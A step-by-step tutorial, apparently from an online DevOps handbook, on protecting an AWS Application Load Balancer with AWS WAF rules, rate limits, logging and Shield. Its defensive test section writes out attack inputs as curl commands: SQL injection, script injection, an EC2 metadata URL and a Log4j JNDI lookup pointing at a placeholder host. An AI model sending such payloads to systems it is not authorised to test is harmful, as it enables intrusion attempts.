<!-- github-only -->

[Home](../../README.md) / [Phase 9: Security, governance and advanced networking](README.md) / AWS WAF and Shield

[← Previous: Site reliability engineering (SRE)](../08-observability-reliability/02-sre.md) · [Phase index](README.md) · [Next: DevSecOps →](02-devsecops.md)

<!-- /github-only -->

# AWS WAF and Shield

> 🎬 **Visual lessons:** browse the [handbook website](https://devops-aws-handbooks.vercel.app/)\
> **Guide 1 of 4** in Phase 9: Security, governance and advanced networking\
> **Know first:** The load balancer guide, and S3 and CloudFront.\
> **Author:** [Bayazid Hasan](https://bayazid.xyz/)

<!-- github-only -->

## Contents

- [Part A: What WAF and Shield do](#part-a-what-waf-and-shield-do)
  - [What a web application firewall does](#what-a-web-application-firewall-does)
  - [What DDoS protection is](#what-ddos-protection-is)
  - [The words you will see](#the-words-you-will-see)
  - [Shield Standard and Shield Advanced](#shield-standard-and-shield-advanced)
  - [The target architecture](#the-target-architecture)
- [Part B: Create the web ACL and attach it to lab-alb](#part-b-create-the-web-acl-and-attach-it-to-lab-alb)
  - [Step 1: Check what you need first](#step-1-check-what-you-need-first)
  - [Step 2: Create IP sets for your allow and block lists](#step-2-create-ip-sets-for-your-allow-and-block-lists)
  - [Step 3: Create the web ACL with AWS managed rule groups](#step-3-create-the-web-acl-with-aws-managed-rule-groups)
  - [Step 4: Start in Count mode, then switch to Block](#step-4-start-in-count-mode-then-switch-to-block)
  - [Step 5: Check resource-level DDoS protection on the ALB](#step-5-check-resource-level-ddos-protection-on-the-alb)
- [Part C: Your own rules](#part-c-your-own-rules)
  - [Step 6: Add a rate-based rule](#step-6-add-a-rate-based-rule)
  - [Step 7: Add IP set rules, a geo rule and custom rules with labels](#step-7-add-ip-set-rules-a-geo-rule-and-custom-rules-with-labels)
  - [Step 8: Turn on logging and read the logs](#step-8-turn-on-logging-and-read-the-logs)
  - [Step 9: Set the final rule order](#step-9-set-the-final-rule-order)
  - [Step 10: Test the rules with curl](#step-10-test-the-rules-with-curl)
- [Part D: Useful AWS CLI commands](#part-d-useful-aws-cli-commands)
- [Part E: WAF on CloudFront, and Firewall Manager](#part-e-waf-on-cloudfront-and-firewall-manager)
  - [Step 11: Use WAF with CloudFront](#step-11-use-waf-with-cloudfront)
  - [Firewall Manager in one line](#firewall-manager-in-one-line)
- [Part F: Costs, clean-up and troubleshooting](#part-f-costs-clean-up-and-troubleshooting)
  - [Costs](#costs)
  - [Clean-up](#clean-up)
  - [Troubleshooting](#troubleshooting)
- [Quick checklist](#quick-checklist)

<!-- /github-only -->

This guide puts a web application firewall in front of your lab website and explains how AWS protects it from DDoS attacks. It builds on the same lab as your other guides: region **Asia Pacific (Mumbai) ap-south-1**, VPC lab-vpc with public and private subnets and the NAT gateway lab-nat, and the Application Load Balancer **lab-alb** (security group alb-sg) in front of your Nginx web servers in the private subnets (app-1a and app-1b, target group web-tg).

**What you will have at the end:** every request to lab-alb first passes through an AWS WAF web ACL. Known attacks (SQL injection, cross-site scripting, Log4j-style exploits), requests from IP addresses with a bad reputation and clients that send too many requests are blocked with a 403 before they ever reach Nginx. You can see every blocked request in CloudWatch Logs, and you know how to test each rule with curl.

**Related guides:** this guide does not repeat how to build the load balancer, CloudFront or CloudWatch. See the [AWS load balancer setup guide](../02-website-on-ec2/05-load-balancer.md), the [S3 and CloudFront guide](../03-storage-databases-monitoring/01-s3-and-cloudfront.md) and the [CloudWatch monitoring guide](../03-storage-databases-monitoring/07-cloudwatch.md).

## Part A: What WAF and Shield do

### What a web application firewall does

A security group works at the network level: it only sees IP addresses and ports. It can say "allow port 443 from anyone", but it cannot see what is inside the request. A **web application firewall (WAF)** works at layer 7, the HTTP level. It reads each request (the URL path, query string, headers, cookies, body, the client IP and its country) and decides whether to let it through.

Typical things a WAF stops:

- **Injection attacks:** SQL injection in a login form or a query string, for example id=1' OR '1'='1.
- **Cross-site scripting (XSS):** a script tag hidden in a comment or search box.
- **Known exploits:** requests that target known bugs, such as Log4j, or paths such as /.env and /wp-admin that scanners try on every site.
- **Bad sources:** IP addresses known for attacks, anonymous proxies, or countries you don't serve.
- **Floods from one client:** a single IP sending hundreds of requests a minute to your login page.

AWS WAF is a managed service: you don't run any server for it. You attach it to an Application Load Balancer, a CloudFront distribution, an API Gateway REST API, an AppSync API, a Cognito user pool, an App Runner service, a Verified Access instance or an Amplify app. It does not attach to an EC2 instance or a Network Load Balancer directly.

### What DDoS protection is

A **distributed denial of service (DDoS)** attack floods your site from thousands of machines at once so that real visitors can't get in. There are two broad kinds:

- **Network and transport layer attacks (layers 3 and 4):** floods of packets, such as SYN floods or UDP reflection attacks. They try to fill the network pipe or exhaust connections.
- **Application layer attacks (layer 7):** floods of real-looking HTTP requests, such as thousands of GET requests per second to your home page or search page. These look like normal traffic, so a WAF rule (usually a rate-based rule) is what stops them.

### The words you will see

| Term | Meaning |
| --- | --- |
| Web ACL (protection pack) | The container that holds your rules and is attached to a resource such as lab-alb. The new WAF console calls it a protection pack (web ACL); the classic console calls it a web ACL. Same thing. |
| Rule | One check, with an action. For example "if the query string looks like SQL injection, Block". |
| Rule group | A reusable set of rules. AWS managed rule groups are written and updated by AWS; you can also make your own. |
| Action | Allow, Block, Count, CAPTCHA or Challenge. Count only records a match and lets the request continue. |
| Default action | What happens to a request that no rule allowed or blocked. For a website this is Allow. |
| Priority | The order rules run in, top first. The first rule that allows or blocks a request ends the evaluation. |
| WCU | Web ACL capacity units, a measure of how much work a rule costs. A web ACL can use 1,500 WCUs without an extra charge, and up to 5,000 are allowed; capacity above 1,500 is charged (from 1 February 2027 up to 2,500 are included, see the [pricing page](https://aws.amazon.com/waf/pricing/)). The core rule set alone uses 700. |
| Label | A tag that a rule adds to a request when it matches, for example awswaf:managed:aws:core-rule-set:SizeRestrictions_Body. Later rules can match on labels. |
| Scope | Regional (for an ALB and other regional resources, created in that region) or CloudFront (global, always created in US East (N. Virginia) us-east-1). |

### Shield Standard and Shield Advanced

|  | Shield Standard | Shield Advanced |
| --- | --- | --- |
| Cost | No additional cost, for every AWS customer | Paid subscription. The AWS Shield pricing page (checked Dec 15, 2026) says it starts at 3,000 USD a month with a one-year commitment, plus data transfer charges |
| Turning it on | Automatic. Nothing to do | You subscribe in the Shield console and choose which resources to protect |
| What it covers | Common network and transport layer attacks (SYN floods, UDP reflection) against all AWS resources, including your ALB, CloudFront and Route 53 | Everything in Standard, plus detection tuned to each protected resource, automatic application layer mitigation through WAF, detailed attack reports |
| Help during an attack | None beyond normal AWS Support | The Shield Response Team (needs a Business, Enterprise On-Ramp or Enterprise support plan) |
| Cost protection | No | Credits for scaling charges caused by a DDoS attack on protected resources |
| Who uses it | Everyone, including your lab | Large businesses whose sites must stay up during an attack |

**Important for your lab:** Shield Standard already protects lab-alb and you don't have to do anything. Shield Advanced is a paid subscription with a one-year commitment. **Do not turn it on for a lab or for learning.** In the Shield console you will see a button to subscribe; leave it alone. Everything in this guide works without it.

For application layer floods without Shield Advanced, you use WAF itself: a rate-based rule (Step 6) and, on an ALB, resource-level DDoS protection (Step 5).

### The target architecture

**Diagram in words:**

- Visitor, then Route 53 (www.yourdomain.com is an alias for lab-alb).
- Shield Standard filters network floods in front of the ALB automatically.
- The web ACL lab-alb-waf is attached to lab-alb. AWS WAF checks every HTTP request before the ALB's listener rules run.
- Allowed requests go on to web-tg and your Nginx servers in the private subnets. Blocked requests get a 403 from the ALB and never reach Nginx.
- WAF logs go to the CloudWatch Logs log group aws-waf-logs-lab-alb (or an S3 bucket). Metrics go to CloudWatch.

If you later put CloudFront in front of the site, the web ACL moves to (or is added on) CloudFront instead, as Part E explains.

## Part B: Create the web ACL and attach it to lab-alb

### Step 1: Check what you need first

1. lab-alb is **Active** and you can open your site through it (see the load balancer guide, Step 6). Note its DNS name, for example lab-alb-1234567890.ap-south-1.elb.amazonaws.com.
2. Your IAM user can use AWS WAF. The managed policy AWSWAFConsoleFullAccess (or administrator access) is enough for this lab.
3. The console is set to **Asia Pacific (Mumbai) ap-south-1**. A web ACL for an ALB must be in the same region as the ALB.
4. Find your own public IP (search "what is my IP", or run the command below). You will need it for the allow list.

```bash
curl -s https://checkip.amazonaws.com
```

Set two shell variables on your laptop for the tests in this guide. Use your domain if HTTPS already works; otherwise use the ALB's DNS name over http.

```
SITE=https://www.yourdomain.com
# or, before HTTPS is set up:
SITE=http://lab-alb-1234567890.ap-south-1.elb.amazonaws.com
curl -s -o /dev/null -w "%{http_code}\n" $SITE/
```

The last command should print 200 (or 301 if you used http and the ALB redirects to HTTPS). Note it: after you add WAF, normal requests must still return the same code.

### Step 2: Create IP sets for your allow and block lists

An **IP set** is a named list of IP addresses or CIDR ranges that rules can refer to. Make the IP sets first so you can use them while building the web ACL.

1. Open the **WAF & Shield** console. In the navigation pane, find **IP sets** (in the new console it is under the resources and rules section; in the classic console it is in the left menu).
2. Make sure the region shown is **Asia Pacific (Mumbai)**, not Global (CloudFront).
3. Choose **Create IP set**.
4. **IP set name:** lab-allow-admin. **Description:** My own IP for admin pages. **Region:** Asia Pacific (Mumbai). **IP version:** IPv4.
5. **IP addresses:** your public IP with /32 at the end, for example 103.25.10.20/32. One address or range per line.
6. Choose **Create IP set**.
7. Create a second IP set the same way. **Name:** lab-block-list. For now, put a documentation-only address in it, such as 192.0.2.1/32, so it is not empty. You add real attackers later.

**Note:** IP sets are regional. If you later use WAF on CloudFront, create matching IP sets with the scope Global (CloudFront). A CloudFront web ACL can't use a Mumbai IP set.

**Home internet IPs change.** Most home and mobile connections in Bangladesh get a new public IP from time to time. If your admin pages suddenly return 403, check your IP again and update lab-allow-admin.

### Step 3: Create the web ACL with AWS managed rule groups

AWS now has two WAF consoles. The **new console** uses the name protection pack (web ACL) and offers ready-made packages (Recommended, Essentials, or You build it). The **classic console** walks you through each setting and matches most tutorials. The steps below use the classic console because every choice is visible. In the new console, choose **Resources & protection packs (web ACLs)**, **Add protection pack (web ACL)**, pick **You build it**, and make the same choices.

**Describe the web ACL:**

1. Open the classic console at console.aws.amazon.com/wafv2/homev2 (or switch to it from the new console). In the navigation pane, choose **web ACLs**.
2. Check the region selector says **Asia Pacific (Mumbai)**. Choose **Create web ACL**.
3. **Resource type:** Regional resources. **Region:** Asia Pacific (Mumbai).
4. **Name:** lab-alb-waf. **Description:** WAF for lab-alb. **CloudWatch metric name:** lab-alb-waf. You can't change the name or metric name later.
5. Leave **Web request inspection size limit** at the default. For an ALB, WAF inspects the first 8 KB of a request body.
6. Under **Associated AWS resources**, choose **Add AWS resources**, choose **Application Load Balancer**, tick **lab-alb**, and choose **Add**.
7. Choose **Next**.

**Add the managed rule groups:**

1. Choose **Add rules**, then **Add managed rule groups**.
2. Expand **AWS managed rule groups**. Turn on **Add to web ACL** for these four:
   - **Amazon IP reputation list** (AWSManagedRulesAmazonIpReputationList): blocks IPs that Amazon's threat intelligence has seen attacking, scanning or running bots.
   - **Core rule set** (AWSManagedRulesCommonRuleSet, 700 WCUs): general protection against cross-site scripting, local and remote file inclusion, requests with no user agent, oversized requests and attempts to read the EC2 metadata service. It covers much of the OWASP Top 10.
   - **Known bad inputs** (AWSManagedRulesKnownBadInputsRuleSet, 200 WCUs): Log4j and Java deserialization exploits, a Host header of localhost, and paths that exploits commonly target.
   - **SQL database** (AWSManagedRulesSQLiRuleSet): SQL injection in the query string, body, cookies and URI. Add it because your Laravel apps use MySQL.
3. Leave the others off for now. The list shows **Bot Control** and the fraud control groups (account takeover prevention and account creation fraud prevention) too. These charge extra fees on top of normal WAF pricing, so skip them in the lab. The PHP, WordPress and Linux groups are free to add if your app uses those; for a Laravel app the PHP group is a reasonable later addition.
4. Choose **Add rules** at the bottom.

**Default action and order:**

1. **Default web ACL action for requests that don't match any rules:**  **Allow**. A website allows everything except what your rules block.
2. Choose **Next**. On **Set rule priority**, put them in this order (top runs first):
   1. AWS-AWSManagedRulesAmazonIpReputationList
   2. AWS-AWSManagedRulesKnownBadInputsRuleSet
   3. AWS-AWSManagedRulesCommonRuleSet
   4. AWS-AWSManagedRulesSQLiRuleSet
3. Choose **Next**. On **Configure metrics**, keep **Request sampling options** on (Enable sampled requests). Sampled requests let you see examples of matching requests in the console.
4. Choose **Next**, check the summary, and choose **Create web ACL**.

The web ACL is attached to lab-alb as soon as it is created. Steps 4 to 9 add more rules to it.

**Why this order:** cheap, simple checks go first. An IP reputation check is a quick lookup, so a known bad IP is blocked before WAF spends effort reading the body. Your own custom rules (allow list, block list, rate limit) will go above all of these in Step 9.

### Step 4: Start in Count mode, then switch to Block

A managed rule can block a request your app really needs, for example a large form post or an admin page with SQL-like text. This is called a **false positive**. The safe habit is to add new rules in **Count** mode, watch the logs for a day or two, then switch to Block.

**Put a rule group in Count mode:**

1. Open **web ACLs**, choose **lab-alb-waf**, then the **Rules** tab.
2. Select **AWS-AWSManagedRulesCommonRuleSet** and choose **Edit**.
3. Under the rule group's **Rules**, choose **Override all rule actions** and pick **Count**. (You can also override single rules: each rule has its own action drop-down.)
4. Choose **Save rule**, then **Save** on the web ACL.
5. Do the same for the SQL database group if your app is already live.

In Count mode, matching requests go through to your app, but WAF records the match in the logs and in sampled requests and adds the rule's label to the request.

**Watch for false positives:** after normal use of your site (log in, submit forms, upload a file), open the **Overview** or **Traffic overview** tab of lab-alb-waf and look at **Sampled requests**, or query the logs (Step 8). For each match, ask whether it was a real attack or your own normal traffic.

**Switch to Block:** edit the rule group again and set **Override all rule actions** back to **None** (the rule group's own actions, which are Block). If one single rule causes false positives, leave only that rule on Count and handle it with a label rule (Step 7) instead of turning the whole group off.

For this lab you can go straight to Block once the tests in Step 10 pass, because only you use the site.

### Step 5: Check resource-level DDoS protection on the ALB

When a web ACL is associated with an Application Load Balancer, AWS WAF also gives the ALB **resource-level DDoS protection**. It filters requests from sources that AWS threat intelligence knows are malicious, both by the direct client IP and by IPs in the X-Forwarded-For header. AWS describes it as working without the charges of the WAF managed rule groups.

1. Open lab-alb-waf and choose the **Associated AWS resources** tab.
2. Under **Resource level DDoS protection**, choose **Edit**.
3. Choose a mode:
   - **Active under DDoS** (default and recommended): it only rate-limits known malicious sources when the ALB is under high load or an attack is detected. Normal traffic is not touched.
   - **Always on**: it filters known malicious sources all the time. Stronger, but more likely to affect real visitors who share an IP with a bad source.
4. Keep **Active under DDoS** for the lab and choose **Save changes**.

When it acts, CloudWatch shows the metrics LowReputationPacketsDropped and LowReputationRequestsDenied.

## Part C: Your own rules

### Step 6: Add a rate-based rule

A **rate-based rule** counts requests from each client over a time window, and blocks a client while it is over the limit. It is your main defense against application layer floods, brute-force logins and aggressive scrapers.

Rate-based rule settings (from the AWS WAF developer guide, checked Dec 15, 2026):

- **Evaluation window:** 1, 2, 5 or 10 minutes (60, 120, 300 or 600 seconds). The default is 5 minutes. WAF looks back over this window when it counts.
- **Rate limit:** the number of requests allowed in that window. The lowest allowed setting is 10.
- **Request aggregation:** what to count by. Usually **Source IP address**. Use **IP address in header** (X-Forwarded-For) when a proxy or CloudFront sits in front, and **custom keys** to count by things such as a header, cookie or path.
- **Scope-down statement:** optional. When set, the rule only counts requests that match it, for example only requests to /login.

The limit is approximate: WAF blocks close to the limit but not at the exact request, and it can take a short time after a client goes over before blocking starts.

**Rule 1: a general limit for every IP**

1. lab-alb-waf, **Rules** tab, **Add rules**, **Add my own rules and rule groups**.
2. **Rule type:** Rule builder. **Name:** rate-limit-per-ip. **Type:**  **Rate-based rule**.
3. **Rate limit:** 1000. **Evaluation window:** 5 minutes.
4. **Request aggregation:** Source IP address. **Scope of inspection and rate limiting:** Consider all requests.
5. **Action:** Block. Choose **Add rule**, then **Save**.

1,000 requests in 5 minutes is about 3 a second from one IP, which a real visitor doesn't reach on a small site but a flood does. A busy page with many images and scripts makes many requests, so raise the limit if you see real users blocked.

**Rule 2: a tighter limit on the login page**

1. **Add my own rules and rule groups**, Rule builder. **Name:** rate-limit-login. **Type:** Rate-based rule.
2. **Rate limit:** 20. **Evaluation window:** 1 minute. **Request aggregation:** Source IP address.
3. **Scope of inspection and rate limiting:**  **Only consider requests that match the criteria in a rule statement**.
4. **If a request:** matches the statement. **Inspect:** URI path. **Match type:** Starts with string. **String to match:** /login. **Text transformation:** Lowercase.
5. **Action:** Block. For a friendlier result you can choose **CAPTCHA** instead, which asks the person to solve a puzzle; CAPTCHA attempts are billed separately, so Block is fine for the lab.
6. **Add rule**, then **Save**.

**Behind CloudFront:** if CloudFront sits in front of lab-alb and the web ACL is on the ALB, every request comes from a CloudFront IP. Aggregating by source IP would then group many visitors together. Put the rate-based rule on the CloudFront web ACL instead, or aggregate by **IP address in header** with header X-Forwarded-For.

### Step 7: Add IP set rules, a geo rule and custom rules with labels

**Block list rule:**

1. **Add my own rules and rule groups**. **Rule type:**  **IP set**. **Name:** block-bad-ips.
2. **IP set:** lab-block-list. **IP address to use as the originating address:** Source IP address.
3. **Action:** Block. **Add rule**, **Save**.

When you find an attacker's IP in the logs, add it to lab-block-list (IP sets, lab-block-list, **Add IP address**). You don't need to touch the rule.

**Admin pages only from your IP:** this rule blocks /admin for everyone except the IPs in lab-allow-admin.

1. **Add my own rules and rule groups**, Rule builder. **Name:** admin-only-from-my-ip. **Type:** Regular rule.
2. **If a request:**  **matches all the statements (AND)**.
3. **Statement 1:**  **Inspect** URI path, **Match type** Starts with string, **String to match** /admin, **Text transformation** Lowercase.
4. **Statement 2:** tick **Negate statement results** (NOT). **Inspect** Originates from an IP address in, **IP set** lab-allow-admin.
5. **Action:** Block. **Add rule**, **Save**.

**Geo rule:** WAF can match the country a request comes from (by its IP). Use it with care: blocking whole countries also blocks real visitors and VPN users. A gentle lab example is to count traffic from outside Bangladesh, so you can see where it comes from:

1. **Add my own rules and rule groups**, Rule builder. **Name:** count-outside-bd. **Type:** Regular rule.
2. **If a request:**  **doesn't match the statement (NOT)**. **Inspect:** Originates from a country in. **Country codes:** Bangladesh (BD). **IP address to use to determine the country of origin:** Source IP address.
3. **Action:** Count. **Add rule**, **Save**.

A real use would be to block /admin from outside your country, or to show a CAPTCHA to countries you don't serve. Geo match also adds a label with the country code, such as awswaf:clientip:geo:country:BD, which later rules can use.

**Custom response:** by default a blocked request gets a plain 403. In a rule's Block action you can open **Custom response** and set a status code and a response body (for example a short HTML page that says "Access denied"). You create the body once under the web ACL's **Custom response bodies** tab. This is optional.

**Labels: handle one rule's false positive without turning the group off.** A common problem: the core rule set's SizeRestrictions_BODY rule blocks any request body over 8 KB, so file uploads and long forms fail with 403. The fix uses the label that rule adds:

1. Edit **AWS-AWSManagedRulesCommonRuleSet**. In its rule list, set only **SizeRestrictions_BODY** to **Count**. Keep the rest on their normal action. Save.
2. Add a new rule after the core rule set. Rule builder, **Name:** block-big-body-except-upload. **If a request:**  **matches all the statements (AND)**.
3. **Statement 1:**  **Inspect:** Has a label. **Match scope:** Label. **Match key:** awswaf:managed:aws:core-rule-set:SizeRestrictions_Body.
4. **Statement 2:** tick **Negate statement results**. **Inspect:** URI path, **Starts with string** /upload (use your app's real upload path).
5. **Action:** Block. **Add rule**, **Save**.

Now big bodies are blocked everywhere except your upload path. Labels only work for rules that run later, so this rule must sit below the core rule set in the priority list.

### Step 8: Turn on logging and read the logs

WAF can send a full log record for each request it inspects. The destination name **must start with aws-waf-logs-**, or it won't appear in the list. You can choose CloudWatch Logs, an S3 bucket or an Amazon Data Firehose stream. For a lab, CloudWatch Logs is easiest because you can search it with Logs Insights.

**Create the log group:**

1. Open **CloudWatch** in ap-south-1, **Logs**, **Log groups**, **Create log group**.
2. **Log group name:** aws-waf-logs-lab-alb. **Retention setting:** 1 week (enough for a lab and keeps storage small). **Create**.

The log group must be in the same region and account as the web ACL. For a CloudFront web ACL, that means us-east-1.

**Turn on logging:**

1. Open lab-alb-waf and choose the **Logging and metrics** tab.
2. Under logging, choose **Enable** (or **Edit**).
3. **Logging destination:** CloudWatch Logs log group, then aws-waf-logs-lab-alb.
4. **Redacted fields:** tick the **Authorization** and **Cookie** headers (choose single header and type the name) so passwords and session cookies don't land in your logs.
5. Optional **Filter logs:** to keep the log small, keep only requests whose action is Block or Count and drop the rest.
6. **Save**.

**S3 instead:** create a bucket whose name starts with aws-waf-logs-, for example aws-waf-logs-lab-alb-yourname, and choose it as the destination. WAF writes a compressed file every 5 minutes under AWSLogs/account-id/WAFLogs/region/web-acl-name/year/month/day/hour/minute. S3 is cheaper for long storage; you read it with Athena or by downloading the files.

**Read the logs with CloudWatch Logs Insights:** open **CloudWatch**, **Logs Insights**, choose the log group aws-waf-logs-lab-alb, pick a time range and run one of these queries.

Latest blocked requests and the rule that blocked them:

```
fields @timestamp, action, terminatingRuleId, httpRequest.clientIp, httpRequest.country, httpRequest.uri
| filter action = "BLOCK"
| sort @timestamp desc
| limit 50
```

Which rules block the most:

```
stats count(*) as requests by terminatingRuleId, action
| sort requests desc
```

Top client IPs that were blocked (candidates for lab-block-list):

```
filter action = "BLOCK"
| stats count(*) as blocked by httpRequest.clientIp
| sort blocked desc
| limit 20
```

Requests that matched a rule in Count mode (useful in Step 4):

```
fields @timestamp, httpRequest.clientIp, httpRequest.uri, labels.0.name
| filter @message like /nonTerminatingMatchingRules/ and @message like /COUNT/
| sort @timestamp desc
| limit 50
```

**Fields worth knowing in a log record:** action (ALLOW, BLOCK, COUNT, CAPTCHA, CHALLENGE), terminatingRuleId (the rule that ended evaluation, or Default_Action), ruleGroupList (what each managed group matched, including rules in Count), labels, and httpRequest (clientIp, country, uri, args, httpMethod and headers).

**Metrics and alarms:** WAF also sends metrics to CloudWatch, such as BlockedRequests and AllowedRequests for the web ACL and each rule. To get an email when blocking jumps (a sign of an attack), create an alarm on BlockedRequests as shown in your CloudWatch monitoring guide (Part C), using the lab-alerts SNS topic.

### Step 9: Set the final rule order

Open lab-alb-waf, **Rules** tab, and choose **Edit** on the priority (or use the up and down arrows). A good order, top first:

| Priority | Rule | Action | Why here |
| --- | --- | --- | --- |
| 1 | block-bad-ips | Block | Known attackers stop at once |
| 2 | admin-only-from-my-ip | Block | Protects /admin before anything else |
| 3 | rate-limit-login | Block | Brute force on the login page |
| 4 | rate-limit-per-ip | Block | General floods from one IP |
| 5 | AWS-AWSManagedRulesAmazonIpReputationList | Block | Cheap check against known bad IPs |
| 6 | AWS-AWSManagedRulesKnownBadInputsRuleSet | Block | Known exploits |
| 7 | AWS-AWSManagedRulesCommonRuleSet | Block (SizeRestrictions_BODY on Count) | General attacks; adds labels |
| 8 | block-big-body-except-upload | Block | Must come after the rule that adds its label |
| 9 | AWS-AWSManagedRulesSQLiRuleSet | Block | SQL injection |
| 10 | count-outside-bd | Count | Information only |
| Default | Default action | Allow | Everything else is normal traffic |

Check the **capacity** shown at the top of the Rules tab. Keep it under 1,500 WCUs, the amount with no extra charge. With the core rule set (700), known bad inputs (200), SQL database and IP reputation, plus a few custom rules, you are well under it. Going above 1,500 is allowed (up to 5,000) but adds a charge.

### Step 10: Test the rules with curl

Run these from your laptop. A blocked request returns **403**. A normal request returns 200 (or 301 over http).

**A normal request still works:**

```bash
curl -s -o /dev/null -w "%{http_code}\n" $SITE/
curl -s -o /dev/null -w "%{http_code}\n" $SITE/health
```

**SQL injection (SQL database rule group):**

```bash
curl -s -o /dev/null -w "%{http_code}\n" "$SITE/?id=1%27%20OR%20%271%27%3D%271"
```

**Cross-site scripting (core rule set):**

```bash
curl -s -o /dev/null -w "%{http_code}\n" "$SITE/?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"
```

**No user agent (core rule set, NoUserAgent_HEADER):**

```bash
curl -s -o /dev/null -w "%{http_code}\n" -A "" $SITE/
```

**EC2 metadata address in the query string (core rule set):**

```bash
curl -s -o /dev/null -w "%{http_code}\n" "$SITE/?url=http://169.254.169.254/latest/meta-data/"
```

**Host header of localhost (known bad inputs, Host_localhost_HEADER):**

```bash
curl -s -o /dev/null -w "%{http_code}\n" -H "Host: localhost" $SITE/
```

**Log4j-style string in a header (known bad inputs, Log4JRCE_HEADER):**

```bash
curl -s -o /dev/null -w "%{http_code}\n" -H 'X-Api-Version: ${jndi:ldap://example.com/a}' $SITE/
```

**Admin page from your IP and from elsewhere:** from your laptop /admin should pass WAF (your app may still return 404 if the page doesn't exist). From your phone on mobile data, or from a server with another IP, it should return 403.

```bash
curl -s -o /dev/null -w "%{http_code}\n" $SITE/admin
```

**Rate limit on /login:** send 60 requests in a row and count the status codes. With a limit of 20 per minute you should see some 403s near the end. If you see none, wait a minute and run it again: WAF needs a little time to start blocking.

```bash
for i in $(seq 1 60); do curl -s -o /dev/null -w "%{http_code}\n" $SITE/login; done | sort | uniq -c
```

See which IPs the rate-based rule is blocking right now (get the web ACL ID from the console or from list-web-acls):

```bash
aws wafv2 list-web-acls --scope REGIONAL --region ap-south-1

aws wafv2 get-rate-based-statement-managed-keys --scope REGIONAL --region ap-south-1 \
--web-acl-name lab-alb-waf --web-acl-id YOUR-WEB-ACL-ID --rule-name rate-limit-login
```

Your IP drops off the list on its own once your request rate falls below the limit for the window.

**Check that the tests reached the logs:** run the "Latest blocked requests" query from Step 8. Each test should show with the rule that blocked it. Log records can take a few minutes to arrive.

**Tip:** if a rule group is still in Count mode, these tests return 200 even though they matched. Look for them in the Count query instead.

## Part D: Useful AWS CLI commands

Add --profile your-profile if you don't use the default profile. ALB web ACLs use --scope REGIONAL with --region ap-south-1. CloudFront web ACLs use --scope CLOUDFRONT with --region us-east-1.

```bash
# List web ACLs and IP sets
aws wafv2 list-web-acls --scope REGIONAL --region ap-south-1
aws wafv2 list-ip-sets --scope REGIONAL --region ap-south-1

# Which web ACL is attached to lab-alb
ALB_ARN=$(aws elbv2 describe-load-balancers --names lab-alb --region ap-south-1 \
--query "LoadBalancers[0].LoadBalancerArn" --output text)
aws wafv2 get-web-acl-for-resource --resource-arn "$ALB_ARN" --region ap-south-1

# List the AWS managed rule groups available in this region
aws wafv2 list-available-managed-rule-groups --scope REGIONAL --region ap-south-1

# Show the rules and capacity of one managed rule group
aws wafv2 describe-managed-rule-group --vendor-name AWS \
--name AWSManagedRulesCommonRuleSet --scope REGIONAL --region ap-south-1

# Show the logging setup of the web ACL
aws wafv2 list-logging-configurations --scope REGIONAL --region ap-south-1
```

**Update an IP set from the CLI:** WAF uses a lock token so two changes can't overwrite each other. Read the set first, then send the full new list with the token from that read.

```bash
aws wafv2 get-ip-set --name lab-block-list --scope REGIONAL --region ap-south-1 --id YOUR-IP-SET-ID

aws wafv2 update-ip-set --name lab-block-list --scope REGIONAL --region ap-south-1 \
--id YOUR-IP-SET-ID --lock-token LOCK-TOKEN-FROM-GET \
--addresses 192.0.2.1/32 198.51.100.7/32
```

update-ip-set replaces the whole list, so include the addresses you want to keep.

## Part E: WAF on CloudFront, and Firewall Manager

### Step 11: Use WAF with CloudFront

If you serve the site through CloudFront (see your S3 and CloudFront guide), put the web ACL on the CloudFront distribution. WAF then blocks bad requests at the edge, close to the attacker, before they cross the internet to Mumbai, and Shield Standard protects the CloudFront edge too.

1. In the WAF console, choose **Create web ACL** again. **Resource type:**  **Amazon CloudFront distributions**. The region is fixed to Global (us-east-1); you can't change it.
2. **Name:** lab-cf-waf. Under **Associated AWS resources**, choose your distribution.
3. Add the same managed rule groups and rules as Steps 3 to 7. IP sets must be recreated with the Global (CloudFront) scope. Logging needs a log group named aws-waf-logs-... in us-east-1.
4. **Create web ACL**. CloudFront takes a few minutes to deploy the change.

You can also add protection from the CloudFront side: when you create or edit a distribution, the CloudFront console offers to turn on WAF security protections, which creates a web ACL for you.

**Close the side door:** if CloudFront sits in front of lab-alb, people can still reach the ALB directly by its DNS name and skip the CloudFront web ACL. Two common fixes:

- In alb-sg, replace the 0.0.0.0/0 rules with the AWS managed prefix list com.amazonaws.global.cloudfront.origin-facing, so only CloudFront can reach the ALB.
- Have CloudFront add a secret custom header to origin requests, and add an ALB listener rule (or a WAF rule on a small ALB web ACL) that only forwards requests carrying that header.

### Firewall Manager in one line

**AWS Firewall Manager** applies WAF rules, Shield Advanced protection and security group policies across many accounts in an AWS Organization from one place. It needs AWS Organizations and AWS Config and has its own charges; you won't need it for a single-account lab.

## Part F: Costs, clean-up and troubleshooting

### Costs

From the AWS WAF pricing page (checked Dec 15, 2026). Always check the page again before you rely on these numbers.

- **Current pricing, for usage up to January 31, 2027:** 5 USD a month per web ACL, 1 USD a month per rule, 1 USD a month per managed rule group, and 0.60 USD per million requests. All monthly charges are prorated by the hour. The lab web ACL with four managed groups and a handful of rules comes to roughly 15 to 20 USD a month while it exists.
- **New pricing, for usage from February 1, 2027:** AWS is moving to 0.01 USD per hour for each protected resource (about 7.30 USD a month per resource), plus 0.60 USD per million requests. The charges per web ACL, rule and rule group go away.
- **Premium requests** cost more per million than ordinary ones; the pricing page says which requests count as premium.
- **Extra-cost features:** Bot Control, fraud control, CAPTCHA and Challenge, and going over 1,500 WCUs are charged on top. Leave them off in the lab.
- **Logs:** CloudWatch Logs ingestion and storage are charged by CloudWatch. Use a short retention and the log filter from Step 8.
- **Shield Standard** costs nothing. **Shield Advanced** starts at 3,000 USD a month with a one-year commitment. Don't subscribe for a lab.

Set a budget alert (see your billing guide) so a forgotten web ACL doesn't surprise you.

### Clean-up

A web ACL can't be deleted while it is attached to anything, so detach first:

1. lab-alb-waf, **Associated AWS resources** tab, select lab-alb, **Disassociate**, confirm.
2. **web ACLs**, select lab-alb-waf, **Delete**, type delete to confirm.
3. Do the same for lab-cf-waf (Global scope) if you made it.
4. **IP sets:** delete lab-allow-admin and lab-block-list (and the Global copies). An IP set can't be deleted while a rule uses it, so delete the web ACL first.
5. Delete the log group aws-waf-logs-lab-alb in CloudWatch, or the aws-waf-logs-... S3 bucket (empty it first).
6. Delete any CloudWatch alarms you made on WAF metrics.
7. If you are also done with the load balancer, follow the clean-up section of your load balancer guide.

### Troubleshooting

